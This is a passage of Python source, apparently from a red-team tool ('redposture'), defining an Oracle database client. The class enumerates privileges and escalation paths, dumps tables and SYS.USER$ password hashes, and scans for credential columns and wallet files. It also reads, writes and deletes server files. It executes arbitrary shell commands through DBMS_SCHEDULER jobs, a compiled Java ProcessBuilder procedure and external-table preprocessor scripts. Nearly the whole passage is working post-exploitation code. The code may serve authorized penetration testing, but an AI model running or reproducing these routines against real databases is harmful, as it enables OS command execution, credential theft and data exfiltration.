            except NestedSchedulerCancelled:
                raise
            except Exception:
                continue
            if rows:
                break
        banner = " | ".join(str(row.get("banner_full") or row.get("banner") or "") for row in rows if row)
        if version is None:
            numeric = re.search(r"(?:^|[\n|])\s*Version\s+([0-9]+(?:\.[0-9]+){2,4})\b", banner, re.I)
            release = re.search(r"\bRelease\s+([0-9]+(?:\.[0-9]+){2,4})\b", banner, re.I)
            marketing = re.search(r"Oracle Database\s+([0-9]+[A-Za-z0-9_.]*)", banner)
            match = numeric or release or marketing
            version = match.group(1) if match else None
        return {"banner": banner or None, "version": version}

    def current_context(self) -> dict[str, Any]:
        rows = self.query(
            "select sys_context('USERENV','SESSION_USER') as session_user, "
            "sys_context('USERENV','CURRENT_SCHEMA') as current_schema, "
            "sys_context('USERENV','CON_NAME') as con_name, "
            "sys_context('USERENV','CDB_NAME') as cdb_name from dual",
            limit=1,
        )
        return rows[0] if rows else {}

    def network_service_banners(self) -> list[str]:
        for sql in (
            "select network_service_banner from v$session_connect_info where sid = sys_context('USERENV','SID')",
            "select network_service_banner from v$session_connect_info",
        ):
            try:
                rows = self.query(sql, limit=50)
                banners = [
                    str(row.get("network_service_banner") or "") for row in rows if row.get("network_service_banner")
                ]
                if banners:
                    return banners
            except NestedSchedulerCancelled:
                raise
            except Exception:
                continue
        return []

    def list_pdbs(self) -> list[dict[str, Any]]:
        try:
            return self.query("select name, open_mode, restricted from v$pdbs order by name")
        except NestedSchedulerCancelled:
            raise
        except Exception:
            return []

    def list_users(self) -> list[dict[str, Any]]:
        return self._catalogue_read(
            "can_list_users",
            [
                (
                    "DBA_USERS",
                    "select username, account_status, default_tablespace, profile from dba_users order by username",
                    True,
                ),
                ("ALL_USERS", "select username from all_users order by username", True),
                ("SESSION_USER_ONLY", "select user as username from dual", False),
            ],
        )

    def _catalogue_read(
        self, name: str, queries: list[tuple[str, str, bool]], *, prefer_nonempty: bool = False
    ) -> list[dict[str, Any]]:
        """Keep fallback scopes and failures without changing public row APIs."""
        attempts: list[dict[str, Any]] = []
        evidence: dict[str, Any] = {
            "requested": True,
            "allowed": None,
            "scope": None,
            "complete": False,
            "attempts": attempts,
            "error": None,
        }
        self.read_evidence[name] = evidence
        result: list[dict[str, Any]] = []
        for scope, sql, proves_catalogue in queries:
            try:
                rows = self.query(sql, limit=500)
                if not isinstance(rows, list) or any(not isinstance(row, dict) for row in rows):
                    raise OracleClientError("malformed catalogue rows")
            except NestedSchedulerCancelled:
                raise
            except Exception as exc:
                attempts.append(
                    {
                        "scope": scope,
                        "proves_catalogue": proves_catalogue,
                        "allowed": False if oracle_read_denied(exc) else None,
                        "complete": False,
                        "error": str(exc).strip() or type(exc).__name__,
                    }
                )
            else:
                attempts.append(
                    {
                        "scope": scope,
                        "proves_catalogue": proves_catalogue,
                        "allowed": True,
                        "complete": len(rows) < 500,
                        "incomplete_reason": "row_limit:500" if len(rows) >= 500 else None,
                        "count": len(rows),
                        "error": None,
                    }
                )
                evidence["result_scope"] = scope
                result = rows
            proofs = [attempt for attempt in attempts if attempt["proves_catalogue"]]
            allowed = next((attempt for attempt in proofs if attempt["allowed"] is True), None)
            evidence["allowed"] = (
                True
                if allowed is not None
                else (
                    False
                    if len(proofs) == sum(proof for _, _, proof in queries)
                    and all(attempt["allowed"] is False for attempt in proofs)
                    else None
                )
            )
            evidence["proof_scope"] = allowed["scope"] if allowed else None
            evidence["scope"] = (
                allowed["scope"] if allowed else " | ".join(scope for scope, _, proof in queries if proof)
            )
            evidence["complete"] = allowed["complete"] if allowed else False
            evidence["incomplete_reason"] = allowed.get("incomplete_reason") if allowed else None
            evidence["error"] = (
                None
                if allowed
                else "; ".join(f"{attempt['scope']}: {attempt['error']}" for attempt in proofs if attempt["error"])
                or "catalogue access was not established"
            )
            if attempts[-1]["allowed"] is True and (result or not prefer_nonempty):
                break
        return result

    def list_roles(self) -> list[dict[str, Any]]:
        try:
            return self.query(
                "select granted_role, admin_option, default_role from user_role_privs order by granted_role", limit=500
            )
        except NestedSchedulerCancelled:
            raise
        except Exception:
            return []

    def list_privileges(self) -> list[dict[str, Any]]:
        rows: list[dict[str, Any]] = []
        for sql in (
            "select privilege, admin_option from user_sys_privs order by privilege",
            "select privilege, owner, table_name from user_tab_privs order by privilege, owner, table_name",
        ):
            try:
                rows.extend(self.query(sql, limit=1000))
            except NestedSchedulerCancelled:
                raise
            except Exception:
                continue
        return rows

    def list_schemas(self) -> list[dict[str, Any]]:
        try:
            return self.query("select distinct owner as schema_name from all_tables order by owner", limit=500)
        except NestedSchedulerCancelled:
            raise
        except Exception:
            return []

    def list_tables(self, schema: str | None = None) -> list[dict[str, Any]]:
        if schema:
            return self.query(
                "select owner, table_name, num_rows from all_tables where owner = upper(:owner) order by owner, table_name",
                {"owner": schema},
                limit=1000,
            )
        return self.query("select owner, table_name, num_rows from all_tables order by owner, table_name", limit=1000)

    def iter_tables(self, schema: str | None = None, *, deadline: float | None = None) -> Iterator[dict[str, Any]]:
        if schema:
            yield from self._iter_query(
                "select owner, table_name, num_rows from all_tables where owner = upper(:owner) order by owner, table_name",
                {"owner": schema},
                deadline=deadline,
            )
        else:
            yield from self._iter_query(
                "select owner, table_name, num_rows from all_tables order by owner, table_name", deadline=deadline
            )

    def list_directories(self) -> list[dict[str, Any]]:
        for sql in (
            "select directory_name, directory_path from all_directories order by directory_name",
            "select directory_name, directory_path from dba_directories order by directory_name",
        ):
            try:
                rows = self.query(sql, limit=500)
                if rows:
                    return rows
            except Exception:
                continue
        return []

    def resolve_server_path(self, path: str) -> dict[str, Any]:
        raw_path = str(path or "").strip()
        if not raw_path:
            raise OracleClientError("remote path must not be empty")
        directories = self.list_directories()
        normalized = raw_path.replace("\\", "/")
        candidates: list[tuple[int, str, str, str]] = []
        for row in directories:
            directory_name = str(row.get("directory_name") or row.get("name") or "").strip().upper()
            directory_path = str(row.get("directory_path") or row.get("path") or "").strip().replace("\\", "/")
            if not directory_name or not directory_path:
                continue
            base = directory_path.rstrip("/")
            if normalized == base:
                candidates.append((len(base), directory_name, directory_path, ""))
            elif normalized.startswith(base + "/"):
                candidates.append((len(base), directory_name, directory_path, normalized[len(base) + 1 :]))
        if candidates:
            _, directory_name, directory_path, relative_path = sorted(candidates, reverse=True)[0]
            return {
                "directory": directory_name,
                "directory_path": directory_path,
                "relative_path": relative_path or normalized.rsplit("/", 1)[-1],
            }
        if "/" not in normalized:
            for row in directories:
                directory_name = str(row.get("directory_name") or "").strip().upper()
                if directory_name == "DATA_PUMP_DIR":
                    return {
                        "directory": "DATA_PUMP_DIR",
                        "directory_path": row.get("directory_path"),
                        "relative_path": normalized,
                    }
        raise OracleClientError("no visible Oracle DIRECTORY object maps to remote path")

    def dump_table(self, schema: str, table: str, *, limit: int) -> list[dict[str, Any]]:
        owner = _oracle_sql_identifier(schema)
        table_name = _oracle_sql_identifier(table)
        if not owner or not table_name:
            raise OracleClientError("invalid schema/table name")
        return self.query(f"select * from {owner}.{table_name} fetch first {int(limit)} rows only", limit=limit)

    def iter_table_rows(
        self,
        schema: str,
        table: str,
        *,
        remaining_bytes: Callable[[], int] | None = None,
        deadline: float | None = None,
    ) -> Iterator[dict[str, Any]]:
        owner = _oracle_sql_identifier(schema)
        table_name = _oracle_sql_identifier(table)
        if not owner or not table_name:
            raise OracleClientError("invalid schema/table name")
        yield from self._iter_query(
            f"select * from {owner}.{table_name}",
            remaining_bytes=remaining_bytes,
            deadline=deadline,
            table_source=f"{owner}.{table_name}",
        )

    def check_privesc(self) -> list[dict[str, Any]]:
        self.read_evidence.pop("can_privesc_check", None)
        checks = [
            (
                "CRITICAL",
                "DBA/SYSDBA capability",
                "select case when sys_context('USERENV','ISDBA')='TRUE' then 1 else 0 end as result from dual",
            ),
            ("CRITICAL", "DBA role granted", "select count(*) as result from user_role_privs where granted_role='DBA'"),
            (
                "HIGH",
                "CREATE ANY PROCEDURE privilege",
                "select count(*) as result from user_sys_privs where privilege='CREATE ANY PROCEDURE'",
            ),
            (
                "HIGH",
                "CREATE ANY TRIGGER privilege",
                "select count(*) as result from user_sys_privs where privilege='CREATE ANY TRIGGER'",
            ),
            (
                "HIGH",
                "CREATE JOB / DBMS_SCHEDULER path",
                "select count(*) as result from user_sys_privs where privilege in ('CREATE JOB','CREATE ANY JOB','MANAGE SCHEDULER')",
            ),
            (
                "HIGH",
                "Java execution privileges",
                "select count(*) as result from user_role_privs where granted_role in ('JAVAUSERPRIV','JAVASYSPRIV')",
            ),
            (
                "HIGH",
                "Directory read/write or external table path",
                "select count(*) as result from user_sys_privs where privilege in ('CREATE ANY DIRECTORY','CREATE ANY TABLE')",
            ),
            (
                "HIGH",
                "SELECT ANY DICTIONARY / catalog access",
                "select count(*) as result from user_sys_privs where privilege='SELECT ANY DICTIONARY'",
            ),
            (
                "MEDIUM",
                "DBMS_ADVISOR accessible",
                "select count(*) as result from all_tab_privs where table_name='DBMS_ADVISOR' and privilege='EXECUTE'",
            ),
            ("MEDIUM", "CTXSYS objects accessible", "select count(*) as result from all_objects where owner='CTXSYS'"),
            (
                "MEDIUM",
                "DBMS_CLOUD accessible",
                "select count(*) as result from all_objects where object_name='DBMS_CLOUD'",
            ),
            ("MEDIUM", "Database links visible", "select count(*) as result from all_db_links"),
        ]
        findings: list[dict[str, Any]] = []
        for severity, title, sql in checks:
            try:
                rows = self.query(sql, limit=1)
                raw = next(iter(rows[0].values())) if rows else 0
                count = int(raw or 0)
                ok = count > 0
                findings.append({"severity": severity, "title": title, "result": ok, "count": count, "error": None})
            except NestedSchedulerCancelled as exc:
                self.read_evidence["can_privesc_check"] = {
                    "allowed": None,
                    "scope": "readonly privilege-check suite",
                    "complete": False,
                    "error": str(exc).strip() or "cancelled",
                    "partial_rows": findings,
                }
                raise
            except Exception as exc:
                findings.append(
                    {
                        "severity": severity,
                        "title": title,
                        "result": None,
                        "count": None,
                        "error": str(exc).strip() or type(exc).__name__,
                    }
                )
        return findings

    def _read_directory_file_chunk(self, path: str, *, offset: int = 0, amount: int = 32767) -> dict[str, Any]:
        resolved: dict[str, Any]
        resolved = self.resolve_server_path(path)
        cursor = self.connection.cursor()
        try:
            var_factory = getattr(cursor, "var", None)
            if callable(var_factory):
                output_var = var_factory(str)
                cursor.execute(
                    "declare\n"
                    "  l_file bfile := bfilename(:directory_name, :file_name);\n"
                    "  l_raw raw(32767);\n"
                    "begin\n"
                    "  dbms_lob.fileopen(l_file, dbms_lob.file_readonly);\n"
                    "  l_raw := dbms_lob.substr(l_file, :amount, :offset_value);\n"
                    "  :data := utl_raw.cast_to_varchar2(l_raw);\n"
                    "  dbms_lob.fileclose(l_file);\n"
                    "exception\n"
                    "  when others then\n"
                    "    begin\n"
                    "      if dbms_lob.fileisopen(l_file) = 1 then dbms_lob.fileclose(l_file); end if;\n"
                    "    exception when others then null; end;\n"
                    "    raise;\n"
                    "end;",
                    {
                        "directory_name": resolved["directory"],
                        "file_name": resolved["relative_path"],
                        "amount": max(1, min(int(amount), 32767)),
                        "offset_value": max(1, int(offset) + 1),
                        "data": output_var,
                    },
                )
                return {
                    "method": "bfilename",
                    "ok": True,
                    "directory": resolved.get("directory"),
                    "relative_path": resolved.get("relative_path"),
                    "data": output_var.getvalue(),
                    "offset": int(offset),
                    "error": None,
                }
        finally:
            close = getattr(cursor, "close", None)
            if callable(close):
                close()
        rows = self.query(
            "select utl_raw.cast_to_varchar2(dbms_lob.substr(bfilename(:directory_name, :file_name), :amount, :offset_value)) as data from dual",
            {
                "directory_name": resolved["directory"],
                "file_name": resolved["relative_path"],
                "amount": max(1, min(int(amount), 32767)),
                "offset_value": max(1, int(offset) + 1),
            },
            limit=1,
        )
        return {
            "method": "bfilename",
            "ok": bool(rows),
            "directory": resolved.get("directory"),
            "relative_path": resolved.get("relative_path"),
            "data": rows[0].get("data") if rows else None,
            "offset": int(offset),
            "error": None,
        }

    def os_read(self, path: str, *, max_bytes: int = 32767, fs_mode: str = "auto") -> dict[str, Any]:
        try:
            return self._read_directory_file_chunk(path, offset=0, amount=max_bytes)
        except Exception as exc:
            if fs_mode not in {"auto", "scheduler"}:
                return {"method": "bfilename", "ok": False, "data": None, "error": normalize_oracle_error(exc)}
            return self.scheduler_read_file(path, max_bytes=max_bytes)

    def os_write(self, path: str, data: str, *, fs_mode: str = "auto") -> dict[str, Any]:
        try:
            resolved = self.resolve_server_path(path)
            directory_name = str(resolved["directory"])
            file_name = str(resolved["relative_path"])
            try:
                self.execute(
                    "begin utl_file.fremove(:directory_name, :file_name); exception when others then null; end;",
                    {"directory_name": directory_name, "file_name": file_name},
                )
            except Exception:
                pass
            chunks = [str(data)[idx : idx + 30000] for idx in range(0, len(str(data)), 30000)] or [""]
            for index, chunk in enumerate(chunks):
                mode = "w" if index == 0 else "a"
                self.execute(
                    "declare f utl_file.file_type; begin "
                    "f := utl_file.fopen(:directory_name, :file_name, :mode, 32767); "
                    "utl_file.put(f, :content); "
                    "utl_file.fclose(f); "
                    "end;",
                    {
                        "directory_name": directory_name,
                        "file_name": file_name,
                        "mode": mode,
                        "content": chunk,
                    },
                )
            return {
                "method": "utl_file",
                "ok": True,
                "directory": directory_name,
                "relative_path": file_name,
                "bytes": len(str(data).encode("utf-8")),
                "error": None,
            }
        except Exception as exc:
            if fs_mode not in {"auto", "scheduler"}:
                return {"method": "utl_file", "ok": False, "bytes": 0, "error": normalize_oracle_error(exc)}
            return self.scheduler_write_file(path, data)

    def os_delete(self, path: str, *, fs_mode: str = "auto") -> dict[str, Any]:
        try:
            resolved = self.resolve_server_path(path)
            self.execute(
                "begin utl_file.fremove(:directory_name, :file_name); end;",
                {"directory_name": resolved["directory"], "file_name": resolved["relative_path"]},
            )
            return {
                "method": "utl_file",
                "ok": True,
                "directory": resolved.get("directory"),
                "relative_path": resolved.get("relative_path"),
                "error": None,
            }
        except Exception as exc:
            if fs_mode not in {"auto", "scheduler"}:
                return {"method": "utl_file", "ok": False, "error": normalize_oracle_error(exc)}
            target_path = self._resolve_scheduler_path(path)
            result = self.scheduler_exec(f"rm -f -- {shlex.quote(target_path)}")
            return {**result, "method": "scheduler_delete", "target_path": target_path}

    def _data_pump_directory(self) -> dict[str, Any]:
        for row in self.list_directories():
            if str(row.get("directory_name") or "").upper() == "DATA_PUMP_DIR":
                return row
        directories = self.list_directories()
        if directories:
            return directories[0]
        raise OracleClientError("no visible Oracle DIRECTORY object for staging")

    def _resolve_scheduler_path(self, path: str) -> str:
        try:
            resolved = self.resolve_server_path(path)
        except Exception:
            return str(path)
        directory_path = str(resolved.get("directory_path") or "").rstrip("/")
        relative_path = str(resolved.get("relative_path") or "").lstrip("/")
        if directory_path and relative_path:
            return f"{directory_path}/{relative_path}"
        if directory_path:
            return directory_path
        return str(path)

    def scheduler_read_file(self, path: str, *, max_bytes: int = 32767, offset: int = 0) -> dict[str, Any]:
        try:
            stage = self._data_pump_directory()
            stage_dir = str(stage.get("directory_path") or "").rstrip("/")
            stage_name = f"rp_read_{uuid.uuid4().hex[:10]}.txt"
            source_path = self._resolve_scheduler_path(path)
            source = shlex.quote(source_path)
            read_command = f"head -c {int(max_bytes)} -- {source}"
            if offset > 0:
                read_command = f"tail -c +{int(offset) + 1} -- {source} | head -c {int(max_bytes)}"
            command = f"{read_command} > {shlex.quote(stage_dir + '/' + stage_name)}"
            exec_result = self.scheduler_exec(command)
            if not exec_result.get("ok"):
                return {"method": "scheduler_readback", "ok": False, "data": None, "error": exec_result.get("error")}
            readback = self._read_directory_file_chunk(stage_name, offset=0, amount=max_bytes)
            cleanup = self.os_delete(stage_name, fs_mode="directory")
            return {
                **readback,
                "method": "scheduler_readback",
                "source_path": source_path,
                "cleanup_ok": cleanup.get("ok"),
            }
        except Exception as exc:
            return {"method": "scheduler_readback", "ok": False, "data": None, "error": normalize_oracle_error(exc)}

    def scheduler_write_file(self, path: str, data: str) -> dict[str, Any]:
        try:
            stage = self._data_pump_directory()
            stage_dir = str(stage.get("directory_path") or "").rstrip("/")
            stage_name = f"rp_write_{uuid.uuid4().hex[:10]}.txt"
            target_path = self._resolve_scheduler_path(path)
            staged = self.os_write(stage_name, data, fs_mode="directory")
            if not staged.get("ok"):
                return {**staged, "method": "scheduler_writeback"}
            command = f"cp -- {shlex.quote(stage_dir + '/' + stage_name)} {shlex.quote(target_path)}"
            exec_result = self.scheduler_exec(command)
            cleanup = self.os_delete(stage_name, fs_mode="directory")
            return {
                "method": "scheduler_writeback",
                "ok": bool(exec_result.get("ok")),
                "bytes": len(str(data).encode("utf-8")),
                "stage_file": stage_name,
                "target_path": target_path,
                "cleanup_ok": cleanup.get("ok"),
                "error": exec_result.get("error"),
            }
        except Exception as exc:
            return {"method": "scheduler_writeback", "ok": False, "bytes": 0, "error": normalize_oracle_error(exc)}

    def scheduler_exec(self, command: str, *, capture_output: bool = False) -> dict[str, Any]:
        job_name = f"REDPOSTURE_JOB_{uuid.uuid4().hex[:16].upper()}"
        output_file = ""
        command_to_run = command
        if capture_output:
            try:
                stage = self._data_pump_directory()
                stage_dir = str(stage.get("directory_path") or "").rstrip("/")
                output_file = f"rp_exec_{uuid.uuid4().hex[:10]}.txt"
                command_to_run = (
                    f"({command}) > {shlex.quote(stage_dir + '/' + output_file)} 2>&1; "
                    f"echo __redposture_exit_code=$? >> {shlex.quote(stage_dir + '/' + output_file)}"
                )
            except Exception:
                output_file = ""
        plsql = (
            "begin\n"
            "dbms_scheduler.create_job(job_name=>:job_name, job_type=>'EXECUTABLE', "
            "job_action=>'/bin/sh', number_of_arguments=>2, enabled=>false, auto_drop=>false);\n"
            "dbms_scheduler.set_job_argument_value(:job_name, 1, '-c');\n"
            "dbms_scheduler.set_job_argument_value(:job_name, 2, :cmd);\n"
            "dbms_scheduler.run_job(:job_name, use_current_session=>true);\n"
            "begin dbms_scheduler.drop_job(:job_name, force=>true); exception when others then null; end;\n"
            "end;"
        )
        result = self.execute(plsql, {"job_name": job_name, "cmd": command_to_run})
        response = {
            "ok": bool(result.get("ok")),
            "job_name": job_name,
            "rowcount": result.get("rowcount"),
            "output": None,
            "output_available": False,
            "error": None,
        }
        if capture_output and output_file:
            readback = self.os_read(output_file, fs_mode="directory")
            cleanup = self.os_delete(output_file, fs_mode="directory")
            response.update(
                {
                    "output": readback.get("data"),
                    "output_available": bool(readback.get("ok")),
                    "output_file": output_file,
                    "cleanup_ok": cleanup.get("ok"),
                    "readback_error": readback.get("error"),
                }
            )
        return response

    def java_exec(self, command: str) -> dict[str, Any]:
        source = r"""
import java.io.*;
public class RedpostureExec {
  public static String run(String cmd) throws Exception {
    Process p = new ProcessBuilder("/bin/sh", "-c", cmd).redirectErrorStream(true).start();
    ByteArrayOutputStream out = new ByteArrayOutputStream();
    InputStream in = p.getInputStream();
    byte[] buf = new byte[4096];
    int n;
    while ((n = in.read(buf)) != -1) { out.write(buf, 0, n); }
    int rc = p.waitFor();
    return "exit_code=" + rc + "\n" + out.toString("UTF-8");
  }
}
"""
        try:
            self.execute("create or replace and compile java source named RedpostureExec as " + source)
            self.execute(
                "create or replace function redposture_java_exec(cmd varchar2) return varchar2 "
                "as language java name 'RedpostureExec.run(java.lang.String) return java.lang.String'"
            )
            rows = self.query("select redposture_java_exec(:cmd) as output from dual", {"cmd": command}, limit=1)
            output = rows[0].get("output") if rows else ""
            return {"ok": True, "output": output, "output_available": True, "error": None}
        except Exception as exc:
            return {"ok": False, "output": None, "output_available": False, "error": normalize_oracle_error(exc)}

    def external_table_exec(self, command: str) -> dict[str, Any]:
        table_name = f"REDPOSTURE_EXT_{uuid.uuid4().hex[:10].upper()}"
        script_name = f"rp_ext_{uuid.uuid4().hex[:10]}.sh"
        location_name = f"rp_ext_{uuid.uuid4().hex[:10]}.dat"
        script = "#!/bin/sh\n" + str(command) + "\n"
        try:
            stage = self._data_pump_directory()
            stage_dir = str(stage.get("directory_path") or "").rstrip("/")
            script_write = self.os_write(script_name, script, fs_mode="directory")
            location_write = self.os_write(location_name, "x\n", fs_mode="directory")
            if not script_write.get("ok") or not location_write.get("ok"):
                return {
                    "ok": False,
                    "output": None,
                    "output_available": False,
                    "error": script_write.get("error") or location_write.get("error"),
                }
            chmod = self.scheduler_exec(f"chmod 700 -- {shlex.quote(stage_dir + '/' + script_name)}")
            if not chmod.get("ok"):
                return {"ok": False, "output": None, "output_available": False, "error": chmod.get("error")}
            self.execute(
                f"create table {table_name} (line varchar2(4000)) organization external "
                "(type oracle_loader default directory DATA_PUMP_DIR access parameters "
                f"(records delimited by newline preprocessor DATA_PUMP_DIR:'{script_name}' fields terminated by X'09') "
                f"location ('{location_name}')) reject limit unlimited"
            )
            rows = self.query(f"select line from {table_name}", limit=200)
            output = "\n".join(str(row.get("line") or "") for row in rows)
            return {
                "ok": True,
                "output": output,
                "output_available": True,
                "table_name": table_name,
                "script_name": script_name,
                "location_name": location_name,
                "error": None,
            }
        except Exception as exc:
            return {"ok": False, "output": None, "output_available": False, "error": normalize_oracle_error(exc)}
        finally:
            try:
                self.execute(f"drop table {table_name} purge")
            except Exception:
                pass
            for item in (script_name, location_name):
                try:
                    self.os_delete(item, fs_mode="directory")
                except Exception:
                    pass

    def dbms_cloud_exec(self, command: str) -> dict[str, Any]:
        try:
            rows = self.query(
                "select owner, object_name, object_type from all_objects where object_name='DBMS_CLOUD'",
                limit=20,
            )
        except Exception as exc:
            return {
                "ok": False,
                "output": None,
                "output_available": False,
                "capability_present": None,
                "error": normalize_oracle_error(exc),
                "command": command,
            }
        if not rows:
            return {
                "ok": False,
                "output": None,
                "output_available": False,
                "capability_present": False,
                "error": "DBMS_CLOUD package is not visible in this database",
                "command": command,
            }
        return {
            "ok": False,
            "output": None,
            "output_available": False,
            "capability_present": True,
            "objects": rows,
            "error": "DBMS_CLOUD is present, but OS command execution requires cloud-specific credentials/procedures",
            "command": command,
        }

    def wallet_artifacts(self, *, max_bytes: int = 32767) -> list[dict[str, Any]]:
        names = ("cwallet.sso", "ewallet.p12", "sqlnet.ora", "tnsnames.ora", "redposture_wallet_hint.txt")
        artifacts: list[dict[str, Any]] = []
        seen: set[tuple[str, str]] = set()
        for directory in self.list_directories():
            directory_name = str(directory.get("directory_name") or "").upper()
            directory_path = str(directory.get("directory_path") or "").rstrip("/")
            if not directory_name:
                continue
            for name in names:
                key = (directory_name, name)
                if key in seen:
                    continue
                seen.add(key)
                candidate_paths = [f"{directory_path}/{name}" if directory_path else name]
                if name not in candidate_paths:
                    candidate_paths.append(name)
                for candidate_path in candidate_paths:
                    result = self.os_read(candidate_path, max_bytes=max_bytes)
                    if not result.get("ok"):
                        continue
                    artifacts.append(
                        {
                            "directory": directory_name,
                            "directory_path": directory_path,
                            "file_name": name,
                            "path": candidate_path,
                            "method": result.get("method"),
                            "data": result.get("data"),
                            "bytes": len(str(result.get("data") or "").encode("utf-8")),
                        }
                    )
                    break
        return artifacts

    def sensitive_scan(self) -> list[dict[str, Any]]:
        patterns = ["%PASSWORD%", "%TOKEN%", "%SECRET%", "%API%KEY%", "%SSN%", "%EMAIL%"]
        findings: list[dict[str, Any]] = []
        for pattern in patterns:
            try:
                findings.extend(
                    self.query(
                        "select owner, table_name, column_name from all_tab_columns where upper(column_name) like :pattern order by owner, table_name, column_name",
                        {"pattern": pattern},
                        limit=200,
                    )
                )
            except Exception:
                continue
        return findings

    def password_hashes(self) -> list[dict[str, Any]]:
        self.password_hash_metadata = []
        rows = self._catalogue_read(
            "can_read_hashes",
            [
                ("SYS.USER$.SPARE4", "select name, spare4 from sys.user$ where spare4 is not null", True),
                (
                    "DBA_USERS.PASSWORD_VERSIONS",
                    "select username, password_versions from dba_users where password_versions is not null",
                    False,
                ),
            ],
            prefer_nonempty=True,
        )
        if self.read_evidence["can_read_hashes"].get("result_scope") == "DBA_USERS.PASSWORD_VERSIONS":
            self.password_hash_metadata = rows
            return []
        return rows

    def db_links(self) -> list[dict[str, Any]]:
        return self._catalogue_read(
            "can_list_dblinks",
            [
                (
                    "DBA_DB_LINKS",
                    "select owner, db_link, username, host from dba_db_links order by owner, db_link",
                    True,
                ),
                ("USER_DB_LINKS", "select db_link, username, host from user_db_links order by db_link", True),
            ],
            prefer_nonempty=True,
        )


def close_quietly(client_or_connection: Any) -> None:
    try:
        close = getattr(client_or_connection, "close", None)
        if callable(close):
            close()
    except Exception:
        return


__all__ = [
    "OracleAccountExpiredError",
    "OracleAccountLockedError",
    "OracleAuditClient",
    "OracleAuthError",
    "OracleClientError",
    "OracleConnectConfig",
    "OracleDependencyError",
    "OracleNotOracleError",
    "OracleReadBudgetError",
    "OracleServiceError",
    "OracleTnsError",
    "build_oracle_dsn",
    "build_tns_connect_packet",
    "classify_oracle_error",
    "classify_nne_policy",
    "close_quietly",
    "connect_oracle",
    "json_safe",
    "normalize_oracle_error",
    "parse_listener_dump",
    "parse_tns_packet",
    "tns_listener_command",
    "tns_service_fingerprint",
]
